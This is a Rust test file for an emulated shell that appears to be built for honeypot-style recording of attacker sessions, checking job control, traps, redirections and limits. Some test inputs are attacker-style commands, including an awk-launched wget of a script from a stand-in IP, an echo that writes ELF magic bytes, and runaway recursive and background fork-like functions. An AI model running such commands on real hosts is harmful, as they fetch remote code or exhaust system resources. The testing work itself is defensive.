//! Behaviour of the shell language that a host shell cannot be compared on: job control,
//! the interrupt key, traps, `exec`, and the limits on the newer constructs.

mod common;

use common::*;
use rsh_clishell::event::ShellEvent;
use rsh_clishell::shell::{MemFs, ShellDialect, ShellPersona};
use rsh_clishell::{Hooks, Limits, SessionOptions, ShellSession};

fn session(hooks: Hooks, opts: SessionOptions) -> ShellSession {
    let persona: ShellPersona = shell_persona("root");
    let fs: MemFs = fs();
    ShellSession::shell(bash_like(), persona, Box::new(fs), params(hooks), opts).expect("session")
}

/// An interactive session fed with `input` (lines end with `\r`); the transcript.
async fn typed(input: &str) -> String {
    let (h, _) = hooks();
    let mut s = session(h, pty());
    let (out, _) = drive(&mut s, input.as_bytes()).await;
    show(&out)
}

/// One non-interactive command line: standard output, standard error, status.
async fn script(s: &mut ShellSession, line: &str) -> (String, String, i32) {
    let r = s.exec(line.as_bytes()).await;
    (show(&r.stdout), show(&r.stderr), r.exit_status)
}

fn anomalies(events: &[ShellEvent]) -> Vec<String> {
    events
        .iter()
        .filter_map(|e| match e {
            ShellEvent::Anomaly { kind, .. } => Some(kind.clone()),
            _ => None,
        })
        .collect()
}

#[tokio::test]
async fn jobs_can_be_listed_killed_and_brought_forward() {
    let t = typed(concat!(
        "sleep 100 &\r",
        "sleep 200 &\r",
        "jobs\r",
        "kill %1\r",
        "jobs\r",
        "bg\r",
        "fg %2\r",
        "jobs; echo end\r",
        "fg\r",
        "exit\r",
    ))
    .await;
    assert!(t.contains("[1] "), "{t}");
    assert!(t.contains("Running                 sleep 100"), "{t}");
    assert!(t.contains("Terminated                 sleep 100"), "{t}");
    assert!(t.contains("job 2 already in background"), "{t}");
    assert!(t.contains("sleep 200\r\n"), "{t}");
    assert!(t.contains("-sh: fg: current: no such job"), "{t}");

    let (h, _) = hooks();
    let mut s = session(h, line_mode());
    let (_, err, status) = script(&mut s, "sleep 5 & fg").await;
    assert_eq!((err.as_str(), status), ("-sh: fg: no job control\n", 1));
}

/// One command line in a session of its own (a shell that has exited runs nothing more).
async fn once(line: &str) -> (String, String, i32) {
    script(&mut session(hooks().0, line_mode()), line).await
}

#[tokio::test]
async fn kill_reaches_the_shell_and_its_table_only() {
    // A script that signals itself stops, with the status of the signal.
    let (out, _, status) = once("echo a; kill $$; echo b").await;
    assert_eq!((out.as_str(), status), ("a\n", 143));
    let (out, _, status) = once("trap 'echo caught' TERM; kill $$; echo b").await;
    assert_eq!((out.as_str(), status), ("caught\nb\n", 0));
    // From a subshell as well.
    let (out, _, status) = once("(kill -9 $$); echo b").await;
    assert_eq!((out.as_str(), status), ("", 137));
    // A child shell ends alone.
    let (out, _, _) = once("sh -c 'kill $$; echo no'; echo $?").await;
    assert_eq!(out, "143\n");
    // Processes of the persona's table are not the session's to signal away; others do
    // not exist.
    let (_, err, status) = once("kill 1").await;
    assert_eq!((err.as_str(), status), ("", 0));
    let (_, err, status) = once("kill 99999").await;
    assert!(err.contains("No such process") && status == 1, "{err}");
}

#[tokio::test]
async fn traps_run_on_the_interrupt_key_and_on_exit() {
    // The interrupt key is typed ahead and arrives while `sleep` runs. A terminal drops
    // what was typed after it.
    let t = typed("trap 'echo caught-int' INT\rsleep 5; echo not\r\x03").await;
    assert!(t.contains("\r\ncaught-int\r\n"), "{t}");
    assert!(!t.contains("\r\nnot\r\n"), "{t}");
    // `trap ''` ignores the key.
    let t = typed("trap '' INT\rsleep 5; echo survived\r\x03").await;
    assert!(t.contains("\r\nsurvived\r\n"), "{t}");
    // Without a trap the rest of the line is dropped.
    let (h, obs) = hooks();
    let mut s = session(h, pty());
    let (out, _) = drive(&mut s, b"sleep 5; echo not\r\x03").await;
    assert!(!show(&out).contains("\r\nnot\r\n"), "{}", show(&out));
    assert!(
        events_of(&obs)
            .iter()
            .any(|e| matches!(e, ShellEvent::Signal { .. }))
    );
    let t = typed("trap 'echo bye-bye' EXIT\recho still\rexit\r").await;
    let (still, bye) = (t.find("\r\nstill"), t.find("\r\nbye-bye"));
    assert!(still.is_some() && still < bye, "{t}");
}

#[tokio::test]
async fn exec_redirections_stay_and_exec_commands_replace_the_shell() {
    let (h, _) = hooks();
    let mut s = session(h, line_mode());
    let (out, _, _) = script(&mut s, "cd /tmp; exec > log; cd /; echo one; echo two").await;
    assert_eq!(out, "");
    // The redirection belongs to the shell and lasts; the file did not move with `cd`.
    let (out, err, _) = script(&mut s, "echo three; cat /tmp/log >&2").await;
    assert_eq!((out.as_str(), err.as_str()), ("", "one\ntwo\nthree\n"));
    // Captures still capture.
    let (out, err, _) = script(&mut s, "x=$(echo sub); echo \"$x\" | tr a-z A-Z >&2").await;
    assert_eq!((out.as_str(), err.as_str()), ("", "SUB\n"));

    let mut s = session(hooks().0, pty());
    let (out, summary) = drive(
        &mut s,
        b"exec nosuch\recho here\rexec echo gone\recho never\r",
    )
    .await;
    let t = show(&out);
    assert!(
        t.contains("\r\nhere\r\n") && t.contains("\r\ngone\r\n"),
        "{t}"
    );
    assert!(!t.contains("\r\nnever\r\n"), "{t}");
    assert_eq!(summary.commands, 3);
}

#[tokio::test]
async fn process_substitutions_and_arrays_are_bounded() {
    let (h, obs) = hooks();
    let mut s = session(h, line_mode());
    let line = format!("cat {} | wc -l", "<(echo x) ".repeat(40));
    let (out, _, _) = script(&mut s, &line).await;
    assert_eq!(out.trim(), "16", "sixteen are open at once");
    let (out, _, _) = script(&mut s, "a=({1..4000} {1..4000}); echo ${#a[@]}").await;
    assert_eq!(out, "4096\n");
    let big = "b=x; for i in {1..17}; do b=$b$b; done; c=(); for i in {1..200}; do c[$i]=$b; done; echo ${#c[@]}";
    let (out, _, _) = script(&mut s, big).await;
    let kept: usize = out.trim().parse().expect("count");
    assert!(kept < 42, "4 MiB of 100 kB values: {kept}");
    let seen = anomalies(&events_of(&obs));
    assert!(seen.iter().any(|k| k == "variable_limit"), "{seen:?}");
    assert!(seen.iter().any(|k| k == "variable_memory"), "{seen:?}");
}

/// Recursion through every construct ends by a limit, on an ordinary thread stack.
#[tokio::test]
async fn runaway_recursion_stops_within_the_stack() {
    for line in [
        "f() { f; }; f",
        "f() { echo $(f); }; f",
        "f() { cat <(f); }; f",
        "f() { eval 'f'; }; f",
        "f() { (f); }; f",
        "f() { f | cat; }; f",
        "f() { f & }; f",
        "f() { [[ $(f) ]] && f; }; f",
        "f() { a=($(f)) b=$(f) f; }; f",
        "f() { x=1 f <<E\n$(f)\nE\n}; f",
        "trap 'kill $$' TERM; kill $$",
        "trap 'false' ERR; false",
        "f() { trap f EXIT; (exit 1); }; (f)",
        "echo 'sh /tmp/r; . /tmp/r' > /tmp/r; . /tmp/r",
        "exec() { exec x; }; exec",
        "f() { exec 2>&1 > >(f); }; f",
        "awk 'function g(n) { return g(n + 1) } BEGIN { g(0) }'",
        "awk 'function g(n) { while (n < 9) { if (n >= 0) { n = 1 + (2 * g(n (1))) } } } BEGIN { g(0) }'",
        "f() { awk 'function g() { g() } BEGIN { g() }'; f; }; f",
    ] {
        // Returning at all is the point: no overflow, no hang.
        let _ = once(line).await;
    }
}

/// `[[ ]]` without a host to compare with: a bad regular expression is a status, not a
/// failure, and quoting makes the pattern literal.
#[tokio::test]
async fn double_bracket_regular_expressions() {
    let (h, _) = hooks();
    let mut s = session(h, line_mode());
    let (out, _, _) = script(&mut s, "r='('; [[ a =~ $r ]]; echo $?").await;
    assert_eq!(out, "2\n");
    let (out, _, _) = script(
        &mut s,
        "[[ axb =~ \"a.b\" ]] || [[ axb =~ a.b ]] && echo re",
    )
    .await;
    assert_eq!(out, "re\n");
}

#[tokio::test]
async fn a_quoted_expansion_of_nothing_is_still_a_word() {
    let (out, _, _) = once(concat!(
        "f() { echo -n \"$# \"; }; ",
        "f \"$nope\"; f \"${nope}\"; f \"$nope$nope2\"; f \"${nope-}\"; f \"\"; f $nope; f \"$@\"; ",
        "[ -n \"$nope\" ] && echo yes || echo no",
    ))
    .await;
    assert_eq!(out, "1 1 1 1 1 0 0 no\n");
}

#[tokio::test]
async fn a_redirection_that_cannot_write_fails_the_command() {
    let (h, _) = hooks();
    let mut p = params(h);
    p.limits.max_file_bytes = 1100;
    let mut s = ShellSession::shell(
        bash_like(),
        shell_persona("root"),
        Box::new(fs()),
        p,
        line_mode(),
    )
    .expect("session");
    let (_, _, status) = script(
        &mut s,
        "for i in {1..100}; do echo 0123456789 >> /tmp/f; done",
    )
    .await;
    assert_eq!(status, 0);
    for line in [
        "echo x >> /tmp/f",
        "{ echo x; } >> /tmp/f",
        "printf x >> /tmp/f",
    ] {
        let (_, err, status) = script(&mut s, line).await;
        assert_eq!(status, 1, "{line}: {err}");
        assert!(!err.is_empty(), "{line}");
    }
}

#[tokio::test]
async fn each_command_runs_before_an_error_after_it_is_met() {
    for line in [
        "echo a\nif; then\n",
        "sh -c 'echo a\nif; then'",
        "printf 'echo a\\nif; then\\n' | sh",
        "eval 'echo a\nif; then'",
        "printf 'echo a\\nif; then\\n' > /tmp/s; sh /tmp/s",
        "printf 'echo a\\nif; then\\n' > /tmp/s; . /tmp/s",
    ] {
        let (out, err, status) = once(line).await;
        assert_eq!((out.as_str(), status), ("a\n", 2), "{line}");
        assert!(err.contains("syntax error"), "{line}: {err}");
    }
    // The whole line of the error is dropped, and so is what a compound it sits in held.
    for line in ["echo a; if; then", "{\necho a\n;;\n}", "echo a \"open"] {
        let (out, _, status) = once(line).await;
        assert_eq!((out.as_str(), status), ("", 2), "{line}");
    }
    // A script that ends before the bad line never meets it.
    let (out, err, status) = once("echo a\nexit 3\nif; then\n").await;
    assert_eq!((out.as_str(), err.as_str(), status), ("a\n", "", 3));
}

#[tokio::test]
async fn downloads_stay_on_record_around_an_unsupported_construct() {
    let (h, obs) = hooks();
    let mut s = session(h, line_mode());
    let line = "wget http://h.example/one\n\
                echo ${x@Q}; wget 'http://h.example/two?a=1&b=2'\n\
                curl http://h.example/three";
    s.exec(line.as_bytes()).await;
    let seen: Vec<(String, String)> = obs
        .events()
        .iter()
        .filter_map(|e| match e {
            ShellEvent::DownloadAttempt { url, outcome, .. } => {
                Some((url.clone(), outcome.clone()))
            }
            _ => None,
        })
        .collect();
    let urls: Vec<&str> = seen.iter().map(|s| s.0.as_str()).collect();
    assert_eq!(
        urls,
        [
            "http://h.example/one",
            "http://h.example/two?a=1&b=2",
            "http://h.example/three"
        ]
    );
    assert_ne!(seen[0].1, "unsupported", "the first one ran");
    assert_eq!(seen[1].1, "unsupported");
    assert_eq!(seen[2].1, "unsupported");
}

#[tokio::test]
async fn bytes_that_are_not_text_pass_through_variables_unchanged() {
    for (line, expected) in [
        (r#"x=$(printf "\377\376"); printf %s "$x" | wc -c"#, "2\n"),
        (r#"x=$(printf "\377\376"); echo ${#x}"#, "2\n"),
        (
            r#"printf '\377a\n' | { read y; printf %s "$y" | wc -c; }"#,
            "2\n",
        ),
        (
            r#"for i in $(printf '\376 \377'); do printf %s "$i" | wc -c; done"#,
            "1\n1\n",
        ),
        (
            r#"a=$(printf '\377'); b=$(printf '\376'); [ "$a" = "$b" ] || echo differ"#,
            "differ\n",
        ),
        (
            r#"export Z=$(printf '\377'); env | grep '^Z=' | wc -c"#,
            "4\n",
        ),
        (r#"set -- $(printf '\377'); printf %s "$1" | wc -c"#, "1\n"),
        (r#"v=$(printf 'x\377y'); echo "${v#x}" | wc -c"#, "3\n"),
        (r#"v=$(printf 'x\377y'); echo "${v%y}" | wc -c"#, "3\n"),
        (
            r#"f() { printf %s "$1" | wc -c; }; f "$(printf '\377\377')""#,
            "2\n",
        ),
        (
            r#"a=($(printf '\377 \376')); printf %s "${a[@]}" | wc -c"#,
            "2\n",
        ),
        (
            r#"x=$(printf '\377'); eval "y='$x'"; printf %s "$y" | wc -c"#,
            "1\n",
        ),
        (
            r#"x=$(printf 'a\377'); case "$x" in a?) echo one;; *) echo other;; esac"#,
            "one\n",
        ),
        // Text that uses the characters values are kept in is text all the same.
        ("x=\u{f7ff}; printf %s \"$x\" | wc -c", "3\n"),
        (
            r#"x=$(printf '\357\237\277'); printf %s "$x" | wc -c"#,
            "3\n",
        ),
    ] {
        let (out, err, _) = once(line).await;
        // `wc` pads its count.
        let words = |s: &str| s.split_whitespace().map(str::to_owned).collect::<Vec<_>>();
        assert_eq!(words(&out), words(expected), "{line}: {err}");
    }
}

#[tokio::test]
async fn echo_and_printf_take_octal_escapes_as_the_dialect_says() {
    // `printf %b` takes `\NNN` in every shell; `echo` only where the dialect says so.
    let (out, _, _) = once(r"printf '%b' '\101\0102'").await;
    assert_eq!(out, "AB");
    let (out, _, _) = once(r"echo -ne '\101\0102'").await;
    assert_eq!(out, r"\101B");
    let (h, _) = hooks();
    let mut s = ShellSession::shell(
        busybox(),
        shell_persona("root"),
        Box::new(fs()),
        params(h),
        line_mode(),
    )
    .expect("session");
    let (out, _, _) = script(&mut s, r"echo -ne '\101\0102\177\105\114\106' | wc -c").await;
    assert_eq!(out.trim(), "6");
    let (out, _, _) = script(&mut s, r"echo -e '\105\114\106'").await;
    assert_eq!(out, "ELF\n");
}

#[tokio::test]
async fn a_read_only_variable_refuses_every_change() {
    let busy = |line: &'static str| async move {
        let mut s = ShellSession::shell(
            busybox(),
            shell_persona("root"),
            Box::new(fs()),
            params(hooks().0),
            line_mode(),
        )
        .expect("session");
        script(&mut s, line).await
    };
    // As the dialect says: this shell ends.
    for line in [
        "readonly r=1; r=2; echo no",
        "readonly r=1; unset r; echo no",
        "readonly r=1; export r=2; echo no",
        "readonly r=1; readonly r=2; echo no",
        "readonly r=1; for r in a; do echo no; done; echo no",
        "readonly r=1; r=2 true; echo no",
        "f() { local r=5; echo no; }; readonly r=1; f; echo no",
        "readonly r=1; : $((r=2)); echo no",
    ] {
        let (out, err, status) = busy(line).await;
        assert_eq!((out.as_str(), status), ("", 2), "{line}: {err}");
        assert!(err.contains("r: is read only"), "{line}: {err}");
    }
    // `read` only fails, a subshell ends alone, and a child shell has no mark.
    let (out, _, _) = busy("readonly r=1; echo x | { read r; echo $? $r; }").await;
    assert_eq!(out, "2 1\n");
    let (out, _, _) = busy("readonly r=1; (r=2; echo no); echo $? $r").await;
    assert_eq!(out, "2 1\n");
    let (out, _, _) = busy("readonly r=1; export r; sh -c 'r=2; echo $r'; echo $r").await;
    assert_eq!(out, "2\n1\n");
    let (out, _, _) = busy("readonly r=1 q; readonly -p").await;
    assert_eq!(out, "readonly q\nreadonly r='1'\n");

    // The bash-like dialect drops the line of an assignment, and goes on after a command.
    let (out, err, status) = once("readonly r=1; r=2; echo no").await;
    assert_eq!((out.as_str(), status), ("", 1), "{err}");
    let (out, _, _) = once("readonly r=1; unset r; echo $? $r").await;
    assert_eq!(out, "1 1\n");
    let (out, _, _) = once("declare -r r=1; r=2 true; echo $? $r").await;
    assert_eq!(out, "0 1\n");
    let (out, _, _) = once("readonly r=1; (r=2; echo no); echo yes $r").await;
    assert_eq!(out, "yes 1\n");
    // At a prompt the next line runs.
    let t = typed("readonly r=1\rr=2; echo no\recho yes $r\rexit\r").await;
    assert!(t.contains("yes 1") && !t.contains("\r\nno"), "{t}");
}

#[tokio::test]
async fn a_child_shell_takes_its_option_flags() {
    for (line, expected, status) in [
        (r#"sh -e -c "false; echo no""#, "", 1),
        (r#"sh -ec "false; echo no"; echo st=$?"#, "st=1\n", 0),
        (r#"sh -o errexit -c "false; echo no""#, "", 1),
        (r#"sh -c "false; echo yes""#, "yes\n", 0),
        (r#"sh -u -c 'echo ${nothing}; echo no'"#, "", 1),
        (r#"sh -c 'echo $0 $1' zero one"#, "zero one\n", 0),
        ("printf 'false\\necho no\\n' > /tmp/s; sh -e /tmp/s", "", 1),
        // The flags are the child's alone.
        (r#"sh -e -c true; false; echo yes"#, "yes\n", 0),
        ("echo 'echo $1' | sh -s -- piped", "piped\n", 0),
    ] {
        let (out, err, got) = once(line).await;
        assert_eq!((out.as_str(), got), (expected, status), "{line}: {err}");
    }
}

#[tokio::test]
async fn path_decides_whether_a_program_is_found() {
    for (line, expected) in [
        ("PATH=/nope; ls /etc/hostname; echo $?", "127\n"),
        ("PATH=/nope cat /etc/hostname; echo $?", "127\n"),
        ("PATH=; wget http://h.example/x; echo $?", "127\n"),
        // The shell's own commands and full paths need no PATH.
        ("PATH=/nope; echo ok; cd /tmp; pwd", "ok\n/tmp\n"),
        (
            "PATH=/nope; /bin/ls /etc/hostname; echo $?",
            "/etc/hostname\n0\n",
        ),
        ("PATH=/nope:/bin; ls /etc/hostname", "/etc/hostname\n"),
        // As dash, bash and BusyBox answer it.
        ("unset PATH; ls /etc/hostname; echo $?", "127\n"),
    ] {
        let (out, err, _) = once(line).await;
        assert_eq!(out, expected, "{line}: {err}");
    }
    let (_, err, status) = once("PATH=/nope; ls").await;
    assert_eq!(status, 127);
    assert!(err.contains("not found"), "{err}");
}

#[tokio::test]
async fn descriptors_above_two_are_opened_written_read_and_closed() {
    for (line, expected) in [
        (
            "exec 3>f; echo x >&3; echo y >&3; exec 3>&-; cat f",
            "x\ny\n",
        ),
        ("echo z >&3; echo st=$?", "st=1\n"),
        (
            "exec 3>&1; exec >log; echo inlog; echo screen >&3; exec 1>&3 3>&-; cat log",
            "screen\ninlog\n",
        ),
        ("{ echo b >&3; echo c; } 3>h; cat h", "c\nb\n"),
        (
            "x=$( { echo out; echo err >&2; } 3>&1 1>&2 2>&3 ); echo \"x=$x\"",
            "x=err\n",
        ),
        (
            "printf '1\\n2\\n3\\n' >n; exec 4<n; read a <&4; read -u 4 b; echo $a$b; cat <&4",
            "12\n3\n",
        ),
        (
            "printf '1\\n2\\n' >n; while read l <&5; do echo l=$l; done 5<n",
            "l=1\nl=2\n",
        ),
        (
            "{ echo quiet; echo loud >&3; } 3>&1 >l2; cat l2",
            "loud\nquiet\n",
        ),
        (
            "exec 3>g; (echo sub >&3); echo pipe >&3 | cat; cat g",
            "sub\npipe\n",
        ),
        (
            "exec 4>&1; v=$(echo past >&4; echo held); echo v=$v",
            "past\nv=held\n",
        ),
        ("eval 'echo ev >&6' 6>e; cat e", "ev\n"),
    ] {
        let (out, err, _) = once(line).await;
        assert_eq!(out, expected, "{line}: {err}");
    }
    let (_, err, status) = once("echo a >&9").await;
    assert_eq!(status, 1);
    assert!(err.contains("Bad file descriptor"), "{err}");
}

#[tokio::test]
async fn ampersand_redirection_is_a_matter_of_the_grammar() {
    let (out, err, _) = once("echo a &>f; echo \"[$(cat f)]\"").await;
    assert_eq!(out, "[a]\n", "{err}");
    let mut d = ShellDialect::from_yaml(&fixture("illustrative-busybox.yaml")).expect("parse");
    d.grammar.amp_redirect = false;
    let d = d.compile(Limits::default().template_fuel).expect("compile");
    let (h, _obs) = hooks();
    let mut plain = ShellSession::shell(
        d,
        shell_persona("root"),
        Box::new(fs()),
        params(h),
        SessionOptions::default(),
    )
    .expect("session");
    let (out, err, _) = script(&mut plain, "echo a &>f; echo \"[$(cat f)]\"").await;
    assert_eq!(out, "a\n[]\n", "{err}");
}

#[tokio::test]
async fn computed_variables_and_printf_into_a_variable_come_from_the_dialect() {
    let mut d = ShellDialect::from_yaml(&fixture("illustrative-busybox.yaml")).expect("parse");
    d.grammar.arrays = true;
    d.variables.insert("UID".into(), "{{ uid }}".into());
    d.variables
        .insert("SHELL_VERSION".into(), "{{ facts.shell_version }}".into());
    d.readonly_variables = vec!["UID".into()];
    d.computed.random = Some("RANDOM".into());
    d.computed.random_max = 9;
    d.computed.pipeline_status = Some("PIPESTATUS".into());
    d.options.insert("printf.assign".into(), true.into());
    d.options.insert("readonly_exits".into(), false.into());
    let d = d.compile(Limits::default().template_fuel).expect("compile");
    let mut persona = shell_persona("root");
    persona.facts["shell_version"] = "0.0-illustrative".into();
    let (h, _obs) = hooks();
    let mut s = ShellSession::shell(
        d,
        persona,
        Box::new(fs()),
        params(h),
        SessionOptions::default(),
    )
    .expect("session");
    for (line, expected) in [
        ("echo $UID $SHELL_VERSION", "0 0.0-illustrative\n"),
        // As in bash, the rest of the line of a refused assignment is not run.
        ("UID=5; echo no", ""),
        ("echo $UID", "0\n"),
        ("env | grep -c SHELL_VERSION", "0\n"),
        (
            "false | true | false; echo ${PIPESTATUS[@]}; echo ${PIPESTATUS[0]}",
            "1 0 1\n0\n",
        ),
        (
            "if true; then false | true; fi; echo ${PIPESTATUS[@]}",
            "1 0\n",
        ),
        ("printf -v x '%03d' 7; echo $x", "007\n"),
        ("printf -v 'a[2]' hi; echo ${a[2]}", "hi\n"),
        ("printf -- '%s\\n' -v", "-v\n"),
        (
            "n=0; while [ $n -lt 40 ]; do r=$RANDOM; [ $r -le 9 ] || echo $r; n=$((n+1)); done",
            "",
        ),
    ] {
        let (out, err, _) = script(&mut s, line).await;
        assert_eq!(out, expected, "{line}: {err}");
    }
    let (out, _, _) = script(&mut s, "echo $((RANDOM % 1))${RANDOM:+set}").await;
    assert_eq!(out, "0set\n");
    // A dialect that names none has none.
    let (out, _, _) = once("echo \"[$RANDOM$UID]\"; false | true; echo \"[$PIPESTATUS]\"").await;
    assert_eq!(out, "[]\n[]\n");
}

#[tokio::test]
async fn unset_f_removes_the_function_and_leaves_the_variable() {
    let (out, err, status) = once("x=1; x() { echo f; }; unset -f x; echo $x; x").await;
    assert_eq!((out.as_str(), status), ("1\n", 127), "{err}");
    let (out, err, _) = once("x=1; x() { echo f; }; unset -v x; echo \"[$x]\"; x").await;
    assert_eq!(out, "[]\nf\n", "{err}");
}

/// What the host's awk cannot be asked: the order of an array's keys differs, and `next`
/// inside a function is a GNU and BusyBox extension.
#[tokio::test]
async fn awk_functions_beyond_the_host_reference() {
    for (line, want) in [
        (
            "printf '1\\n2\\n' | awk 'function skip() { next } $1 == 1 { skip() } { print }'",
            "2\n",
        ),
        (
            "printf '1\\n2\\n' | awk 'function no() { next } no() { print \"no\" } END { print NR }'",
            "2\n",
        ),
        (
            "awk 'function f() { g_missing() } BEGIN { f() }'; echo ran",
            "ran\n",
        ),
    ] {
        let (out, ..) = once(line).await;
        assert!(out.ends_with(want), "{line}: {out:?}");
    }
}

/// A program the interpreter refuses still shows what it was to fetch.
#[tokio::test]
async fn refused_awk_programs_report_their_downloads() {
    let (h, obs) = hooks();
    let mut s = session(h, line_mode());
    script(
        &mut s,
        // A function defined twice: no awk runs this program.
        "awk 'function f() {} function f() {} BEGIN { system(\"wget http://203.0.113.9/a.sh -O /tmp/a\") }'",
    )
    .await;
    let urls: Vec<_> = obs
        .events()
        .iter()
        .filter_map(|e| match e {
            ShellEvent::DownloadAttempt { url, outcome, .. } => {
                Some((url.clone(), outcome.clone()))
            }
            _ => None,
        })
        .collect();
    assert_eq!(
        urls,
        [(
            "http://203.0.113.9/a.sh".to_owned(),
            "unsupported".to_owned()
        )]
    );
}

#[tokio::test]
async fn a_loop_that_spends_the_command_budget_is_reported() {
    let (h, obs) = hooks();
    let mut s = session(h, line_mode());
    script(&mut s, "while true; do :; done").await;
    assert!(anomalies(&obs.events()).contains(&"command_budget".to_owned()));
}
